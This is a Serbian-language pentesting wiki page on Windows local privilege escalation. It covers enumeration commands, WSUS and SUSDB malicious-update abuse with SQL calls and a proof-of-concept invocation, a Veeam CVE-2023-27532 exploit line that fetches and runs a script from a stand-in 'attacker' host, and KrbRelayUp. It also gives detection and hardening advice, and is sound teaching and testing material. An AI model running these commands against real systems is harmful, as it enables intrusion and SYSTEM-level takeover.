# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Podizanje lokalnih privilegija u Windowsu

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Најбољи алат за проналажење вектора локалне ескалације привилегија у Windows-у:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Ova stranica objedinjuje opštu metodologiju za podizanje privilegija u Windowsu iz nekoliko temeljnih vodiča.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Praktični tok enumeracije oslanja se i na radionice zajednice i kontrolne liste.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Istorijski materijal o napadima obuhvata i DerbyCon prezentaciju o podizanju privilegija u Windowsu.<sup>[[5]](#references)</sup>

Za sažet pregled koristite [kontrolnu listu za lokalno podizanje privilegija](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Osnove Windowsa

### <span class="translation-source-anchor" id="access-tokens"></span>Pristupni tokeni

**Ako ne znate šta su pristupni tokeni u Windowsu, pročitajte sledeću stranicu pre nego što nastavite:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL-ovi – DACL-ovi/SACL-ovi/ACE-ovi

**Više informacija o ACL-ovima – DACL-ovima/SACL-ovima/ACE-ovima potražite na sledećoj stranici:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Nivoi integriteta

**Ako ne znate šta su nivoi integriteta u Windowsu, pročitajte sledeću stranicu pre nego što nastavite:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Bezbednosne kontrole u Windowsu

U Windowsu postoje različiti mehanizmi koji mogu **da vas spreče da vršite enumeraciju sistema**, pokrećete izvršne datoteke ili čak **otkriju vaše aktivnosti**. Trebalo bi da **pročitate** sledeću **stranicu** i **izvršite enumeraciju** svih ovih **mehanizama** **odbrane** pre nego što započnete enumeraciju za podizanje privilegija:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Fizički pristup može da omogući i da se izmena UEFI NVRAM-a van mreže pretvori u DMA napad pre pokretanja sistema i lanac izmena memorije Windows `SYSTEM` procesa:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Admin Protection / tiho podizanje privilegija putem UIAccess-a

Procesi UIAccess pokrenuti putem `RAiLaunchAdminProcess` mogu se zloupotrebiti za dostizanje nivoa High IL bez upita, kada se zaobiđu AppInfo provere bezbedne putanje. Ovde pogledajte namenski postupak za zaobilaženje UIAccess/Admin Protection:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Propagacija preko registra za pristupačnost Secure Desktop-a može se zloupotrebiti za proizvoljan upis u registar kao SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Novije verzije Windowsa uvele su i **SMB putanju za proizvoljan port** za lokalno podizanje privilegija, gde se privilegovana lokalna NTLM autentifikacija odražava preko ponovo upotrebljene SMB TCP veze:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Informacije o sistemu

Za popis lokalnog sistema iz postojeće PowerShell sesije pogledajte [Enumeracija Windowsa pomoću .NET-a](../basic-powershell-for-pentesters/dotnet-enumeration.md). Ovi primeri dopunjuju provere u nastavku, bez pokretanja zasebnih izvršnih programa za enumeraciju.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Enumeracija informacija o verziji

Proverite da li postoje poznate ranjivosti u verziji Windowsa (proverite i primenjene zakrpe).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Експлоатације по верзијама

Овај [сајт](https://msrc.microsoft.com/update-guide/vulnerability) је користан за претраживање детаљних информација о безбедносним рањивостима компаније Microsoft. Ова база података садржи више од 4.700 безбедносних рањивости, што показује **огромну површину за нападе** коју представља Windows окружење.

**На систему**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas има уграђен watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — пописује верзију оперативног система, инсталиране исправке и могуће кандидате из одговарајућих безбедносних упозорења; проверите тачан производ и накнадне исправке пре него што закључите да се резултат односи на ваш систем.

За локалну експлоатацију специфичну за одређену верзију, проверите **архитектуру покренутог процеса** , као и архитектуру оперативног система. На 64-битном систему Windows, 32-битни процес подлеже [WOW64 преусмеравању система датотека](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` се обично разрешава на 32-битни системски директоријум, док `%windir%\Sysnative` том процесу омогућава приступ изворном системском директоријуму. Овај псеудоним није доступан 64-битном процесу. Издање ОС-а или кандидат за недостајућу KB исправку не доказује да је систем рањив; упоредите верзију система која је тренутно покренута, инсталирану или накнадну исправку, архитектуру процеса, и предуслове за експлоатацију са [Microsoft безбедносним билтеном](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) за конкретан проблем.

За пример оштећења меморије сервиса погледајте [помераје у прстену дељене меморије за MIDI којима управља клијент](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Објављени помераји стека важе само за тестирано издање; добијање приступа као `LOCAL SERVICE` разликује се од каснијег корака [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) за прелазак на `SYSTEM`.<sup>[[44]](#references)</sup>

**Локално, уз информације о систему**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**GitHub репозиторијуми експлоатација:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Окружење

Да ли су неки акредитиви или корисни подаци сачувани у променљивим окружења?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>PowerShell историја

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

[Профил PowerShell-а у који може да се уписује](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) представља засебан траг за извршавање при покретању; проверите да ли корисник са већим привилегијама заиста учитава тај профил пре него што га сматрате путем за ескалацију.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>Датотеке транскрипта PowerShell-а

Како да ово укључите можете сазнати у [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` је само пример. [Смернице за транскрипцију PowerShell-а](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) обично чувају датотеке у фасцикли Documents сваког корисника, али поставка `OutputDirectory` или `Start-Transcript -OutputDirectory` може да преусмери датотеке у дељену или скривену фасциклу. Пре него што прегледате транскрипт, проверите ефективну путању за излаз и ACL датотеке: транскрипт може да садржи аргументе команди и њихов излаз, укључујући акредитиве. Čitljiv transkript predstavlja trag samo ako njegov sadržaj otkriva upotrebljiv identitet sa višim privilegijama i ako taj identitet može da se prijavi u relevantnom kontekstu.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Evidentiranje PowerShell modula

Beleže se detalji izvršavanja PowerShell pipeline-ova, uključujući izvršene komande, pozive komandi i delove skripti. Međutim, možda neće biti zabeleženi svi detalji izvršavanja niti rezultati.

Da biste ovo omogućili, pratite uputstva u odeljku „Datoteke transkripta“ u dokumentaciji i izaberite **„Evidentiranje modula“** umesto **„PowerShell transkripcija“**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Poslednjih 15 događaja iz PowerShell evidencija možete prikazati izvršavanjem:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **evidentiranje blokova skripti**

Beleži se potpuna aktivnost i celokupan sadržaj izvršavanja skripte, čime se osigurava dokumentovanje svakog bloka koda tokom izvršavanja. Ovim postupkom čuva se sveobuhvatan revizijski trag svake aktivnosti, koristan za forenzičku analizu i analizu zlonamernog ponašanja. Detaljnim beleženjem svih aktivnosti u trenutku izvršavanja pruža se uvid u proces.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Događaji evidentiranja blokova skripti nalaze se u Windows Event Viewer-u na putanji: **Evidencije aplikacija i usluga > Microsoft > Windows > PowerShell > Operativno**.\
Poslednjih 20 događaja možete prikazati pomoću:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Internet podešavanja

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Diskovi

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Ranije smernice sažele su rizik na sledeći način:

Sistem može biti kompromitovan ako se ažuriranja ne preuzimaju preko http**S** , već preko http.

WSUS krajnja tačka koja koristi HTTP predstavlja trag za proveru mogućeg presretanja metapodataka ažuriranja. Eksploatacija takođe zavisi od toga da li klijent koristi taj WSUS server, da li napadač može da presretne ili kontroliše njegov saobraćaj i od pravila klijenta za poverenje u ažuriranja i njihovu instalaciju. Sama URL adresa ne dokazuje izvršavanje koda. [Microsoft preporučuje TLS za WSUS metapodatke](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Najpre proverite da li mreža koristi WSUS ažuriranja bez SSL-a tako što ćete izvršiti sledeće u cmd-u:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Ili sledeće u PowerShell-u:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Ako dobijete neki od sledećih odgovora:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

I ako je `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` ili `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` jednako `1`.

Prvobitna izjava o primenljivosti glasila je:

Tada je **moguća eksploatacija.** Ako je poslednji registar jednak 0, WSUS unos će biti zanemaren.

Када је `UseWUServer` подешен на `1`, Windows Update користи конфигурисану интранет услугу. Ово потврђује предуслов за путању пресретања HTTP саобраћаја, али не доказује да је могуће пресретање, прихватање злонамерних ажурирања или инсталација са повишеним привилегијама. Када је подешен на `0`, та конкретна конфигурисана WSUS крајња тачка није изабрана том смерницом.

Да бисте искористили ове рањивости, можете користити алате као што су: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)— ово су наоружане MiTM скрипте за експлоатацију којима се „лажна“ ажурирања убацују у WSUS саобраћај који није заштићен SSL-ом.

Истраживање прочитајте овде:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Прочитајте цео извештај овде**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Укратко, ова грешка искоришћава следећи пропуст:

> Ако можемо да изменимо прокси за локалног корисника, а Windows Updates користи прокси конфигурисан у поставкама Internet Explorer-а, онда можемо локално да покренемо [PyWSUS](https://github.com/GoSecure/pywsus), пресретнемо сопствени саобраћај и покренемо код са повишеним привилегијама на свом систему.
>
> Поред тога, пошто WSUS услуга користи поставке тренутног корисника, користиће и његово складиште сертификата. Ако генеришемо самопотписани сертификат за име WSUS хоста и додамо га у складиште сертификата тренутног корисника, моћи ћемо да пресретнемо WSUS саобраћај и преко HTTP-а и преко HTTPS-а. WSUS не користи механизме налик HSTS-у за спровођење провере сертификата по принципу „веруј при првој употреби“. Ако корисник верује представљеном сертификату и он садржи исправно име хоста, услуга ће га прихватити.

Ову рањивост можете искористити алатом [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (када буде објављен).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Злоупотреба ажурирања којима управља WSUS администратор

Постоји и посебан пут ако тренутни идентитет може да **објављује и одобрава** ажурирања на WSUS серверу. Проверите ефективно чланство у групи `WSUS Administrators` на серверу и све делегиране WSUS дозволе, а затим утврдите која група клијентских рачунара би примила одобрено ажурирање. [Microsoft захтева привилегије администратора WSUS-а за одобравање ажурирања](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), и [документује однос поверења при објављивању](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): клијенти морају да верују сертификату за потписивање који се користи за локално објављени садржај. Пре него што ово сматрате путем за ескалацију привилегија, потврдите да је кандидат за ажурирање потписан и прихваћен, да је применљив на циљ и да је инсталиран у контексту са вишим привилегијама. Само HTTP вредност `WUServer` или назив групе не потврђују те услове.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Злоупотреба прилагођених ажурирања у SUSDB-у: непотписани корисни садржаји преко `.txt`/`.esd`

Ово је другачији пропуст на граници поверења од пресретања HTTP везе са WSUS-ом: предуслов је довољан приступ **ускладиштеним процедурама базе WSUS (`SUSDB`)** да би се објавило и одобрило прилагођено ажурирање. Један практичан начин приступа јесте прослеђивање налога рачунара WSUS сервера узводно ка засебном MSSQL серверу на коме се налази `SUSDB`; тачан предуслов зависи од конкретне примене, зато прво набројте дозволе `EXECUTE`, уместо да претпоставите да су потребна права SQL администратора.<sup>[[38]](#references)[[39]](#references)</sup>

Za zasebnu putanju napada koja prosleđuje autentifikaciju WSUS klijenta sa HTTP/8530 na LDAP, SMB ili AD CS, pogledajte [Zloupotreba WSUS HTTP-a za NTLM prosleđivanje](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Potvrdite prosleđivanje ka eksternoj bazi podataka i dozvole za procedure

U implementacijama u kojima WSUS koristi eksterni SQL Server, najpre proverite da li nalog WSUS servera može da se autentifikuje na bazi podataka i da li NTLM prosleđivanje stiže do tog slušaoca. SQL uloga servera može da omogući procedure za objavljivanje ažuriranja čak i kada su direktni upisi u tabele zabranjeni; neuspešan `UPDATE` nad bazom `SUSDB` ne znači da je objavljivanje onemogućeno. Pre pokušaja prilagođenog ažuriranja, proverite efektivni identitet, članstvo u ulogama i dozvole za procedure u ovlašćenoj SQL sesiji.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Definicije procedura u upotrebi i instalirani `SoftwareDistributionPackage.xsd` korisni su pri rekonstrukciji važećih metapodataka ažuriranja. I nadređeni paket i podređeni korisni teret zahtevaju `UpdateIdentity` (tip fragmenta `1`), `LocalizedProperties` (`4`) i `ExtendedProperties` (`2`); zabeležite lokalni ID revizije koji vraća svaki poziv funkcije `spImportUpdate` i održavajte doslednost odnosa paketa, kontrolnih suma, veličine, URL-a sadržaja i revizije. Ovo je tok objavljivanja sa očuvanjem stanja, tako da jedan uspešan poziv uskladištene procedure nije dokaz izvršavanja na strani klijenta.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Izradite, usmerite i odobrite ažuriranje

Tok rada sa prilagođenim ažuriranjem koristi legitimne WSUS procedure kao ograničeni API za objavljivanje. Važni prelazi stanja su:<sup>[[38]](#references)</sup>

| Faza | Relevantne uskladištene procedure |
| --- | --- |
| Uvezite metapodatke ažuriranja | `spImportUpdate` |
| Sačuvajte XML fragmente preduslova, lokalizovanih i proširenih svojstava | `spSaveXMLFragment` |
| Povežite kontrolnu sumu sadržaja sa URL-om pod kontrolom napadača | `spSetBatchURL` |
| Nabrojte ili napravite grupu računara i dodajte klijenta | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Odobrite instalaciju za tu grupu | `spDeployUpdate` sa `@actionID = 0` i `@isAssigned = 1` |

Naziv datoteke, kontrolne sume, veličina i rukovalac `CommandLineInstallation` moraju da budu međusobno usklađeni u uvezenim metapodacima i fragmentima. Nakon dodeljivanja URL-a sadržaja i ciljne grupe, konačno odobrenje izgleda ovako; koristite nove identifikatore ažuriranja, grupe i implementacije, umesto da ponovo koristite GUID-ove iz primera.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Zaobilaženje potpisa pomoću ekstenzije

WSUS obično odbija proizvoljan nepotpisan izvršni sadržaj. Међутим, у `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` .NET путањи `VerifyFile` поставља се заставица провере сертификата на false када се име достављене датотеке завршава са `.txt` или `.esd`; `CheckCertificateSignature` се затим прескаче, а да се претходно не утврди да ли су бајтови текст или легитимна ESD слика. Зато непромењени PE, назван, на пример, `payload.exe.txt`, може да прође проверу садржаја, а затим га може покренути руковалац за инсталацију ажурирања из командне линије. Ово је грешка у конфузији типова/политике, а не фалсификовање потписа.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Припрема и аутоматизација компатибилне са BITS-ом

Позивањем функције `spDeployUpdate` WSUS преузима регистровани садржај. Извор мора да испуњава HTTP очекивања BITS-а: само доступна URL адреса није довољна јер се пренос обавља почетним низом захтева `HEAD`/`GET` и захтевима за опсеге бајтова. Сервер без подршке за Range изазива WSUS догађај синхронизације `EventId=364`, у коме се наводи да BITS захтева заглавље протокола Range.<sup>[[39]](#references)</sup>

Истраживачки PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) генерише SQL потребан за увоз/фрагмент/URL/групу/низ распоређивања, садржи измењени MSSQL клијент за његово извршавање и испоручује `BitsWebServer.py` за припрему садржаја. Минималан позив у овлашћеном лабораторијском окружењу:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Надзирано извршавање и истрајност поновних покушаја

Интеракција на клијентској страни зависи од смерница. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, опција `4 - Auto download and schedule install`, узрокује да се одобрено ажурирање преузме и инсталира према конфигурисаном распореду, без потребе да га корисник ручно изабере. Током тестирања, ажурирање чији је корисни садржај остао у неуспелом/недовршеном стању понуђено је поново одмах након што је процес повратног позива завршен, па понашање поновног покушавања може да прерасте у истрајност кроз понављано извршавање; то је упадљиво јер клијент приказује стање неуспелог ажурирања.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Правци за откривање и јачање заштите

Корисни правци за проверу на серверској и клијентској страни у овом низу су:<sup>[[39]](#references)</sup>

- Проверите извршавање процедура `spCreateTargetGroup`, `spSetBatchURL` и `spDeployUpdate` у `SUSDB`; истражите нове циљне групе, спољне изворе садржаја, корисне садржаје ажурирања `.txt`/`.esd` и распоређивања која су извели неочекивани субјекти (нарочито налози који нису рачунарски).
- Прегледајте `C:\Program Files\Update Services\LogFiles` у потрази за `ContentSyncAgent`, `FileVerified`, погрешно написаним `FileVerficationFailed` и `EventId=364`; повежите проверу са екстензијом корисног садржаја и његовим потписом у заглављу, уместо да верујете наставку имена.
- Тражите случајеве поновљеног неуспеха/поновних покушаја инсталације Windows Update-а, као и извршавање PE датотека или неочекиване активности подређених процеса/мреже из садржаја са именима која се завршавају на `.txt` или `.esd`.
- Тамо где је подржана, захтевајте Extended Protection for Authentication за услугу базе података и ограничите мрежни приступ бази података на WSUS сервер и овлашћене административне системе. Сведите на минимум и надзирите права `EXECUTE` над процедурама за прилагођена ажурирања.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Аутоматски ажурирачи трећих страна и IPC агената (локално повећање привилегија)

Многи агенти у предузећима излажу IPC интерфејс на localhost адреси и привилеговани канал за ажурирање. Ако се упис може усмерити на сервер нападача, а програм за ажурирање верује лажној основном CA сертификату или примењује слабе провере потписника, локални корисник може да испоручи злонамерни MSI који инсталира услуга SYSTEM. Pogledajte uopštenu tehniku (zasnovanu na Netskope stAgentSvc lancu – CVE-2025-0309) ovde:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM preko TCP porta 9401)

Izvorni opis specifičan za verziju i napomena o izviđanju glasili su:

Veeam B&R < `11.0.1.1261` izlaže lokalnu uslugu na **TCP/9401** koja obrađuje poruke pod kontrolom napadača, čime omogućava izvršavanje proizvoljnih komandi kao **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Izviđanje**: potvrdite da port sluša i proverite verziju, na primer pomoću `netstat -ano | findstr 9401` i `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication i Cloud Connect podrazumevano koriste osnovnu uslugu za rezervne kopije na **TCP/9401**. [Veeamovo bezbednosno obaveštenje](https://www.veeam.com/kb4424) opisuje neautentifikovano otkrivanje šifrovanih akreditiva iz baze podataka konfiguracije unutar perimetra mreže za rezervne kopije; poseban javno dostupan PoC prikazuje putanju do izvršavanja komandi kao **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Usluga može da se veže i za adresu koja nije lokalni računar, zato proverite njenu stvarnu adresu i PID.

- **Izviđanje**: potvrdite da TCP/9401 pripada procesu `Veeam.Backup.Service.exe`, a zatim proverite instalirani proizvod i metapodatke o zakrpama. `netstat -ano | findstr 9401` i `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` jesu pokazatelji, ali nisu potpuna provera zakrpa.
- **Najniže zakrpljene verzije**: Veeam navodi **11a build 11.0.1.1261 P20230227** i **12 build 12.0.0.1420 P20230223** kao prva izdanja koja sadrže ispravku; ranija izdanja su ranjiva. Sama četvorodelna verzija datoteke ne može da razlikuje nezakrpljenu osnovnu verziju od kasnije zakrpe na istom broju verzije. Pre nego što graničnu verziju proglasite ispravljenom, proverite identifikator zakrpe u [istoriji izdanja verzija proizvođača](https://www.veeam.com/kb2680).
- **Eksploatacija**: smestite PoC kao što je `VeeamHax.exe` u isti direktorijum sa potrebnim Veeam DLL datotekama, a zatim pokrenite SYSTEM sadržaj preko lokalne utičnice:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Usluga izvršava komandu kao SYSTEM.

Navedeni PoC prikazuje izvršavanje komandi kao SYSTEM kada su ispunjeni dodatni preduslovi; bezbednosno obaveštenje proizvođača opisuje problem otkrivanja akreditiva.

## KrbRelayUp

Izvorni opis podrazumevanog okruženja glasio je:

U Windows **domenskim** okruženjima, pod određenim uslovima, postoji ranjivost koja omogućava **lokalno podizanje privilegija** . Ti uslovi uključuju okruženja u kojima **potpisivanje LDAP-a nije obavezno,** korisnici imaju sopstvena prava koja im omogućavaju da konfigurišu **delegiranje ograničeno na resurse (RBCD),** a korisnici mogu da kreiraju računare u domenu. Važno je napomenuti da su ovi **preduslovi** ispunjeni uz **podrazumevana podešavanja**.

Lokalni Kerberos relej može da omogući prelaz sa prijave sa nižim privilegijama na privilegovano upisivanje u direktorijum kada se odgovarajući COM server autentifikuje, a identitet koji se prosleđuje ima prava nad ciljanim objektom. [KrbRelay dokumentacija](https://github.com/cube0x0/KrbRelay) opisuje LDAP upise za RBCD i `msDS-KeyCredentialLink` (akreditive u senci); KrbRelayUp automatizuje neke od ovih putanja. Lanac RBCD zahteva odgovarajuću delegaciju i prava nad ciljanim objektom, dok lanac sa akreditivima u senci zahteva pravo upisa ključa akreditiva i KDC koji podržava putanju autentifikacije pomoću sertifikata. Nijedna od ovih putanja ne proizlazi samo iz članstva u domenu.

Proverite smernice stvarnog DC-a za [LDAP potpisivanje](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) i [vezivanje kanala LDAPS-a](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding), ACL objekta za identitet koji se prosleđuje, kao i nivoe autentifikacije i impersonacije izabrane COM klase. Važni su tip prijave pozivaoca i kontekst akreditiva: WinRM sesija može da se ponaša drugačije od interaktivne prijave ili prijave sa novim akreditivima. Rutiranje kroz zaštitni zid/OXID i instalirana ažuriranja takođe mogu da utiču na rezultat. Permisivnu smernicu ili odgovarajuću ACL listu smatrajte kandidatom za pregled; pasivno nabrajanje ne bi smelo da pokreće COM prinudnu aktivaciju, prosleđivanje autentifikacije ili upisivanje u direktorijum. Kredencijal u senci mašinskog naloga može da dovede do mašinske ulaznice i, samo ako taj nalog ima potrebna prava za replikaciju direktorijuma, do zasebnog DCSync puta.

